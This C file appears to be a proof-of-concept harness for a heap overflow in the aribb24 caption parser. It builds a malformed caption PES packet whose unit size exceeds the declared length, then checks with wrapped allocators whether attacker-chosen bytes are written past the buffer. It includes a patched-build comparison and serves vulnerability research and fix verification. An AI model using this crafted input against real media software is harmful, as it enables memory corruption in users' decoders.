/* Real-parser harness for CVE-2026-112280 (aribb24 1.0.3).
 * Builds a caption PES by hand and calls the pinned public arib_parse_pes().
 * No function extraction: the whole pinned parser.c is compiled into this TU.
 * WRAP_ARENA only supplies post-object layout for chosen-byte observation.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#include "aribb24/aribb24.h"
#include "aribb24/parser.h"

#ifdef FIXED
#include "../src/pinned/parser-fixed.c"
#else
#include "../src/pinned/parser.c"
#endif

#ifdef WRAP_ARENA
#define SLACK 4096
typedef struct { void *ptr; size_t req; } rec_t;
static rec_t g_rec[64];
static int g_nrec;

void *__real_calloc(size_t, size_t);
void *__wrap_calloc(size_t n, size_t s)
{
    size_t req = n * s;
    void *p = malloc(req + SLACK);
    if (g_nrec < 64) {
        g_rec[g_nrec].ptr = p;
        g_rec[g_nrec].req = req;
        g_nrec++;
    }
    return p;
}
/* No-op so the post-object bytes stay readable after the parser returns. */
void __wrap_free(void *p) { (void)p; }
#endif

int main(int argc, char **argv)
{
    size_t N = argc > 1 ? (size_t)strtoul(argv[1], NULL, 0) : 64;
    size_t L = argc > 2 ? (size_t)strtoul(argv[2], NULL, 0) : 16;
    unsigned pat = argc > 3 ?
        (unsigned)strtoul(argv[3], NULL, 0) : 0x41;

    if (N > 255 || L > 0xffffff) {
        fprintf(stderr, "BAD_ARGS\n");
        return 2;
    }
    size_t total = 3 + 5 + 1 + 3 + 5 + N;
    unsigned char *buf = (unsigned char *)calloc(1, total);
    size_t k = 0;
    buf[k++] = 0x80;  /* PES data group id */
    buf[k++] = 0xff;  /* private stream id */
    buf[k++] = 0x00;  /* reserved nibble + PES header length 0 */
    buf[k++] = 0x40;  /* group id 0x10 -> statement data */
    buf[k++] = 0x00; buf[k++] = 0x00; buf[k++] = 0x00; buf[k++] = 0x00;
    buf[k++] = 0x00;  /* TMD = 00, no STM skip */
    buf[k++] = (unsigned char)((L >> 16) & 0xff);
    buf[k++] = (unsigned char)((L >> 8) & 0xff);
    buf[k++] = (unsigned char)(L & 0xff);
    buf[k++] = 0x1f;  /* unit separator */
    buf[k++] = 0x20;  /* statement body */
    buf[k++] = 0x00; buf[k++] = 0x00;
    buf[k++] = (unsigned char)(N & 0xff);  /* 24-bit unit size */
    for (size_t i = 0; i < N; i++)
        buf[k++] = (unsigned char)(pat + (i & 3));
    fprintf(stderr, "BEFORE_PARSE TOTAL=%zu K=%zu L=%zu N=%zu PAT=0x%02x\n",
            total, k, L, N, pat);

    arib_instance_t *inst = arib_instance_new(NULL);
    arib_parser_t *p = arib_get_parser(inst);
    arib_parse_pes(p, buf, total);
    size_t sz = 0;
    const unsigned char *d = arib_parser_get_data(p, &sz);
    printf("RC=0 N=%zu L=%zu SUBSIZE=%zu DATA0=%02x\n",
           N, L, sz, d ? (unsigned)d[0] : 0);

#ifdef WRAP_ARENA
    /* The subtitle allocation is the calloc of L+1 bytes in
     * parse_caption_statement_data(); take the last such record. */
    int found = -1;
    for (int i = 0; i < g_nrec; i++)
        if (g_rec[i].req == L + 1) found = i;
    if (found < 0) {
        printf("ALLOC=NONE\n");
        return 3;
    }
    unsigned char *a = (unsigned char *)g_rec[found].ptr;
    size_t first = L + 1;
    int match = 0, words = 0;
    if (first < N) {
        unsigned char observed = a[first];
        unsigned char expect = (unsigned char)(pat + (first & 3));
        match = observed == expect;
        for (size_t off = first; off < N; off++)
            if (a[off] == (unsigned char)(pat + (off & 3))) words++;
        printf("ALLOC=%p FULL=%zu ALLOC_REQ=%zu FIRST_CHOSEN_OFF=%zu "
               "CHOSEN_WORDS=%d FIRST=%02x EXPECT=%02x MATCH=%s "
               "OFFSET=%zu OVERFLOW_START=%zu GAP=%zu CHOSEN_LEN=%zu\n",
               (void *)a, L + 1 + SLACK, L + 1, first, words,
               observed, expect, match ? "YES" : "NO",
               first, L + 1, 0, N - first);
    } else {
        printf("ALLOC=%p FULL=%zu ALLOC_REQ=%zu FIRST_CHOSEN_OFF=-1 "
               "CHOSEN_WORDS=0 MATCH=NO\n",
               (void *)a, L + 1 + SLACK, L + 1);
    }
#endif
    return 0;
}
